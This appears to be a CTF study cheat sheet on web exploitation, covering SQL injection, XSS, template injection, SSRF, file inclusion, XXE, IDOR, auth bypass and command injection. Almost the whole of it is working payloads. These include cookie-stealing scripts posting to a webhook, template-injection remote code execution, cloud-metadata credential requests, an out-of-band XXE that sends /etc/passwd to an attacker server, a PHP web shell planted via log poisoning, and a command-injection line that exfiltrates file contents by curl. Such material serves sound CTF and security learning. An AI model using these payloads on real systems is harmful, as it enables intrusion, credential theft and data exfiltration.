# 🌐 Web Exploitation

> **Goal:** Find and exploit vulnerabilities in web applications to retrieve flags, escalate privileges, or exfiltrate data.

---

## Table of Contents
1. [SQL Injection](#1-sql-injection)
2. [Cross-Site Scripting (XSS)](#2-cross-site-scripting-xss)
3. [Server-Side Template Injection (SSTI)](#3-server-side-template-injection-ssti)
4. [Server-Side Request Forgery (SSRF)](#4-server-side-request-forgery-ssrf)
5. [Local / Remote File Inclusion (LFI/RFI)](#5-local--remote-file-inclusion-lfirfi)
6. [XML External Entity (XXE)](#6-xml-external-entity-xxe)
7. [Insecure Direct Object Reference (IDOR)](#7-insecure-direct-object-reference-idor)
8. [Authentication & Session Bypass](#8-authentication--session-bypass)
9. [Command Injection](#9-command-injection)
10. [Recon & Enumeration](#10-recon--enumeration)

---

## 1. SQL Injection

### What It Is
SQL Injection occurs when user-supplied data is embedded directly into a SQL query without sanitization, letting you alter the query's logic.

### Detection
```
'
''
1=1
1=2
' OR '1'='1
' OR 1=1--
" OR "1"="1
```
A single quote `'` causing a 500 error is your green light.

### Step-by-Step: Manual SQLi

**Step 1 — Find the injection point**
```
https://target.com/item?id=1'
```
Look for: SQL errors, content changes, 500 responses.

**Step 2 — Count columns via ORDER BY**
```sql
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--    -- keep incrementing until error; N-1 = column count
```

**Step 3 — UNION SELECT to extract data**
```sql
' UNION SELECT NULL,NULL,NULL--
' UNION SELECT 1,2,3--                   -- find which columns render on page
' UNION SELECT 1,database(),3--          -- current DB name
' UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables WHERE table_schema=database()--
' UNION SELECT 1,group_concat(column_name),3 FROM information_schema.columns WHERE table_name='users'--
' UNION SELECT 1,group_concat(username,0x3a,password),3 FROM users--
```

**Step 4 — Blind (boolean-based)**
```sql
' AND 1=1--    (normal page)
' AND 1=2--    (different/empty page)
' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='admin')='a'--
```

**Step 5 — Time-based blind**
```sql
' AND SLEEP(5)--                           -- MySQL
'; IF(1=1) WAITFOR DELAY '0:0:5'--         -- MSSQL
' AND 1=(SELECT 1 FROM pg_sleep(5))--      -- PostgreSQL
```

### sqlmap (automated)
```bash
sqlmap -u "http://target.com/page?id=1" --dbs
sqlmap -u "http://target.com/page?id=1" --cookie="session=abc" --dbs
sqlmap -u "http://target.com/page?id=1" -D mydb -T users --dump
sqlmap -u "http://target.com/login" --data="user=admin&pass=test" --dbs
sqlmap -u "http://target.com/page?id=1" --level=5 --risk=3 --dbs
sqlmap -u "http://target.com/page?id=1" --technique=T --dbs   # time-based only
```

### DB-Specific Cheatsheet

| DB | Version | List Tables | Comment Char |
|----|---------|-------------|--------------|
| MySQL | `@@version` | `information_schema.tables` | `--` or `#` |
| PostgreSQL | `version()` | `pg_tables` | `--` |
| MSSQL | `@@version` | `information_schema.tables` | `--` |
| SQLite | `sqlite_version()` | `sqlite_master` | `--` |
| Oracle | `v$version` | `all_tables` | `--` |

### Filter Bypass
```sql
-- Spaces
'/**/UNION/**/SELECT/**/1,2,3--
-- Case
uNiOn SeLeCt
-- Hex-encode strings
0x61646d696e  (= 'admin')
-- Double URL encode
%2527  (= ')
-- Comments as separators
UNION%0aSELECT%0a1,2,3--
```

### 🔗 References
- https://portswigger.net/web-security/sql-injection
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection
- https://pentestmonkey.net/cheat-sheet/sql-injection/mysql-sql-injection-cheat-sheet
- https://owasp.org/www-community/attacks/SQL_Injection

---

## 2. Cross-Site Scripting (XSS)

### What It Is
XSS injects scripts into a page that execute in another user's browser. In CTFs: steal cookies, call admin bots, or trigger actions.

### Types
- **Reflected** — payload in URL, immediately echoed back
- **Stored** — payload persisted to DB, shown to others
- **DOM-based** — client-side JS processes attacker data

### Detection
```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
"><script>alert(1)</script>
javascript:alert(1)
{{7*7}}
```

### Step-by-Step: Cookie Stealing

**Step 1 — Get a listener URL**
Use https://webhook.site — copy your unique URL.

**Step 2 — Inject the payload**
```html
<script>fetch('https://webhook.site/YOUR-ID?c='+document.cookie)</script>
<img src=x onerror="location='https://webhook.site/YOUR-ID?c='+document.cookie">
```

**Step 3 — Trigger it**
- Reflected: craft the URL and send to admin bot
- Stored: submit the payload as a comment/message

**Step 4 — Read the cookie**
Check webhook.site for incoming GET with the `c` parameter.

**Step 5 — Use the cookie**
In browser DevTools → Application → Cookies → set the stolen value, then reload.

### Filter Bypass Payloads
```html
<!-- script tag blocked -->
<svg onload=alert(1)>
<body onload=alert(1)>
<details open ontoggle=alert(1)>
<video src=1 onerror=alert(1)>
<iframe srcdoc="<script>alert(1)</script>">

<!-- quotes filtered -->
<img src=x onerror=alert`1`>
<script>eval(String.fromCharCode(97,108,101,114,116,40,49,41))</script>

<!-- inside attribute, no angle brackets -->
" autofocus onfocus=alert(1) x="
' onmouseover='alert(1)

<!-- JS context break -->
</script><script>alert(1)</script>
\";alert(1)//
```

### DOM XSS Dangerous Sinks
```js
document.write()         innerHTML         outerHTML
eval()                   setTimeout()      setInterval()
location.href            location.assign() document.URL
```

### 🔗 References
- https://portswigger.net/web-security/cross-site-scripting
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection
- https://cheatsheetseries.owasp.org/cheatsheets/XSS_Filter_Evasion_Cheat_Sheet.html
- https://xsshunter.trufflesecurity.com/

---

## 3. Server-Side Template Injection (SSTI)

### What It Is
User input rendered as a template expression. The server evaluates it as code — leads to RCE.

### Detection — The Math Test
```
{{7*7}}      → 49  (Jinja2, Twig)
${7*7}       → 49  (FreeMarker, Groovy, Thymeleaf)
<%= 7*7 %>   → 49  (ERB/Ruby)
#{7*7}       → 49  (Ruby)
*{7*7}       → 49  (Spring)
```

### Engine Fingerprinting
```
{{7*'7'}}   → Jinja2 gives 7777777 | Twig gives 49
```

### Step-by-Step: Jinja2 RCE (Flask)

**Step 1 — Confirm**
```
{{7*7}}  → 49 ✓
```

**Step 2 — Quick RCE payloads**
```python
# Read flag
{{config.__class__.__init__.__globals__['os'].popen('cat /flag.txt').read()}}

# Using lipsum (often available)
{{lipsum.__globals__.os.popen('cat /flag.txt').read()}}

# Via request context
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}

# Full MRO chain (when above are filtered)
{{''.__class__.__mro__[1].__subclasses__()[SUBPROCESS_IDX](['cat','/flag.txt'],stdout=-1).communicate()[0]}}
```

**Step 3 — Find subprocess index**
```python
# Inject this to list all subclasses with indexes
{{''.__class__.__mro__[1].__subclasses__()}}
# Then CTRL+F for "Popen" and note its index
```

### Twig (PHP)
```twig
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
{{["cat /flag.txt"]|filter("system")}}
```

### FreeMarker (Java)
```
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
```

### ERB (Ruby)
```ruby
<%= `cat /flag.txt` %>
<%= system("cat /flag.txt") %>
```

### 🔗 References
- https://portswigger.net/web-security/server-side-template-injection
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection
- https://book.hacktricks.xyz/pentesting-web/ssti-server-side-template-injection
- https://cheatsheet.hackmanit.de/template-injection-table/

---

## 4. Server-Side Request Forgery (SSRF)

### What It Is
Server makes HTTP requests on your behalf — reach internal services, metadata APIs, localhost.

### Detection
Look for URL parameters: `url=`, `src=`, `path=`, `webhook=`, `redirect=`

Point at your webhook and check for hits:
```
url=https://webhook.site/YOUR-ID
```

### Step-by-Step

**Step 1 — Confirm SSRF**
```
url=https://webhook.site/YOUR-ID   → incoming request = SSRF confirmed
```

**Step 2 — Hit localhost**
```
url=http://127.0.0.1/
url=http://localhost/
url=http://0.0.0.0/
```

**Step 3 — Port scan internal services**
```
url=http://127.0.0.1:22     (SSH)
url=http://127.0.0.1:3306   (MySQL)
url=http://127.0.0.1:5432   (PostgreSQL)
url=http://127.0.0.1:6379   (Redis)
url=http://127.0.0.1:8080   (alt web)
url=http://127.0.0.1:9200   (Elasticsearch)
```

**Step 4 — Cloud metadata**
```
# AWS
url=http://169.254.169.254/latest/meta-data/
url=http://169.254.169.254/latest/meta-data/iam/security-credentials/

# GCP
url=http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token

# Azure
url=http://169.254.169.254/metadata/instance?api-version=2021-02-01
```

### Bypass Techniques
```
# Alternate localhost
http://2130706433/        (decimal 127.0.0.1)
http://0x7f000001/        (hex)
http://[::1]/             (IPv6)
http://127.1/             (shorthand)
http://localtest.me/      (DNS → 127.0.0.1)

# Protocol smuggling
file:///etc/passwd
dict://127.0.0.1:6379/info
gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a

# @ trick (bypass regex)
http://attacker.com@127.0.0.1/
http://127.0.0.1#attacker.com
```

### 🔗 References
- https://portswigger.net/web-security/ssrf
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Request%20Forgery
- https://book.hacktricks.xyz/pentesting-web/ssrf-server-side-request-forgery

---

## 5. Local / Remote File Inclusion (LFI/RFI)

### What It Is
Server `include()`s a file whose path comes from user input.

### Detection
Parameters like: `?page=`, `?file=`, `?lang=`, `?template=`

```
?page=../../../../etc/passwd
?page=....//....//....//etc/passwd
?page=..%2F..%2F..%2Fetc%2Fpasswd
```

### Step-by-Step: LFI

**Step 1 — Read /etc/passwd**
```
?page=../../../../etc/passwd
?page=/etc/passwd
?page=....\/....\/etc/passwd
```

**Step 2 — Read PHP source via wrapper**
```
?page=php://filter/convert.base64-encode/resource=index.php
```
Decode the base64 output to see the PHP source.

**Step 3 — Read interesting files**
```
/etc/passwd
/etc/hosts
/var/www/html/config.php
/proc/self/environ
/proc/self/cmdline
/var/log/apache2/access.log    (for log poisoning)
/var/log/nginx/access.log
~/.ssh/id_rsa
```

**Step 4 — LFI to RCE via log poisoning**
```bash
# 1. Poison the log by sending a request with PHP in User-Agent
curl -A "<?php system(\$_GET['cmd']); ?>" http://target.com/

# 2. Include the log file
?page=../../../../var/log/apache2/access.log&cmd=id
```

**Step 5 — PHP wrappers for RCE**
```
# data:// wrapper
?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+&cmd=id
# (base64 of <?php system($_GET['cmd']); ?>)

# expect:// (if enabled)
?page=expect://id
```

### Path Traversal Bypass
```
....//....//            (double-dot-slash bypass)
..%2F..%2F              (URL encode slash)
..%252F..%252F          (double encode)
%2e%2e%2f               (encode dots)
/var/www/images/../../../etc/passwd
```

### 🔗 References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion
- https://book.hacktricks.xyz/pentesting-web/file-inclusion
- https://portswigger.net/web-security/file-path-traversal

---

## 6. XML External Entity (XXE)

### What It Is
XML parser processes external entity references — read local files, SSRF, or RCE.

### Step-by-Step

**Step 1 — Basic file read**
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root><data>&xxe;</data></root>
```

**Step 2 — SSRF via XXE**
```xml
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
```

**Step 3 — Blind XXE (out-of-band)**
```xml
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://your-server/evil.dtd">
  %xxe;
]>
```
`evil.dtd` on your server:
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % wrap "<!ENTITY send SYSTEM 'http://your-server/?x=%file;'>">
%wrap;
&send;
```

**Step 4 — Try SVG if XML not obvious**
```xml
<?xml version="1.0"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<svg>&xxe;</svg>
```

### 🔗 References
- https://portswigger.net/web-security/xxe
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection

---

## 7. Insecure Direct Object Reference (IDOR)

### What It Is
Access control is missing — changing an ID in a request gives you someone else's data.

### Step-by-Step

**Step 1 — Find object references**
```
/api/user/1234
/download?file_id=55
/invoice/00101
/profile?id=2
```

**Step 2 — Manipulate the ID**
- Try sequential: `id=1`, `id=2`, `id=0`, `id=-1`
- Try your own ID ± 1
- Try admin-sounding IDs: `id=0`, `id=1`, `id=admin`

**Step 3 — Check all HTTP methods**
```
GET /api/user/2     → might be blocked
POST /api/user/2    → might work
PUT /api/user/2     → might update
```

**Step 4 — Check indirect references**
- GUIDs/UUIDs can still be IDORs if you find them elsewhere
- Look in API responses for other users' IDs

### 🔗 References
- https://portswigger.net/web-security/access-control/idor
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Direct%20Object%20References

---

## 8. Authentication & Session Bypass

### JWT Attacks
```bash
# Decode JWT (header.payload.signature)
echo "PAYLOAD_PART" | base64 -d

# None algorithm attack — remove signature
header: {"alg":"none","typ":"JWT"}
# Set signature to empty string: header.payload.

# Weak secret brute force
hashcat -a 0 -m 16500 token.jwt wordlist.txt
john --wordlist=wordlist.txt --format=HMAC-SHA256 token.jwt
```

### Common Auth Bypasses
```
# Admin path guessing
/admin
/administrator
/panel
/dashboard
/manage

# Default credentials
admin:admin   admin:password   admin:123456
root:root     guest:guest      test:test

# SQL auth bypass
' OR '1'='1'--
' OR 1=1--
admin'--
' OR 'x'='x

# Type confusion (NoSQL)
{"username": {"$gt": ""}, "password": {"$gt": ""}}

# Password reset abuse
- Reuse old reset tokens
- Manipulate email parameter: user@target.com&victim@target.com
- Weak token entropy (predictable)
```

### Cookie / Session Manipulation
```bash
# Decode Flask session cookie
flask-unsign --decode --cookie "YOUR_COOKIE"
# Forge with known secret
flask-unsign --sign --cookie "{'user':'admin'}" --secret 'secret_key'

# Base64 decode cookie
echo "COOKIE_VALUE" | base64 -d

# Check for role/admin flags in cookie — just flip them
```

### 🔗 References
- https://portswigger.net/web-security/authentication
- https://portswigger.net/web-security/jwt
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/JSON%20Web%20Token

---

## 9. Command Injection

### What It Is
User input is passed to a shell command — inject additional commands.

### Detection
```
; id
| id
|| id
&& id
`id`
$(id)
```

### Step-by-Step
```bash
# Basic injection
ping 127.0.0.1; id
ping 127.0.0.1 | id
ping 127.0.0.1 && cat /flag.txt

# Read flag
; cat /flag.txt
| cat /flag.txt
`cat /flag.txt`
$(cat /flag.txt)

# Blind (no output) — send to webhook
; curl https://webhook.site/YOUR-ID?x=$(cat /flag.txt | base64)
```

### Bypass Techniques
```bash
# Space bypass
cat${IFS}/flag.txt
cat</flag.txt
{cat,/flag.txt}

# Blacklisted keywords
c'a't /flag.txt        (quote insertion)
c\at /flag.txt         (backslash)
/bin/c?t /flag.txt     (glob)
echo "Y2F0IC9mbGFnLnR4dA==" | base64 -d | sh

# Newline bypass
%0a id
%0d%0a id
```

### 🔗 References
- https://portswigger.net/web-security/os-command-injection
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection

---

## 10. Recon & Enumeration

### Directory Busting
```bash
gobuster dir -u http://target.com -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt,bak
ffuf -u http://target.com/FUZZ -w /usr/share/wordlists/dirb/common.txt -e .php,.html,.txt
feroxbuster -u http://target.com -w wordlist.txt
```

### Parameter Discovery
```bash
ffuf -u http://target.com/page?FUZZ=value -w params.txt
# Wordlist: https://github.com/danielmiessler/SecLists/blob/master/Discovery/Web-Content/burp-parameter-names.txt
```

### Tech Fingerprinting
```bash
whatweb http://target.com
wappalyzer (browser extension)
curl -I http://target.com   # headers reveal server/framework
```

### Source Code Review Checklist
- View page source (`Ctrl+U`)
- Check JS files for API keys, endpoints, comments
- Look for `/robots.txt`, `/sitemap.xml`, `/.git/`, `/.env`
- Check `/.git/config` — might leak repo info

### 🔗 References
- https://github.com/danielmiessler/SecLists
- https://github.com/OJ/gobuster
- https://github.com/ffuf/ffuf
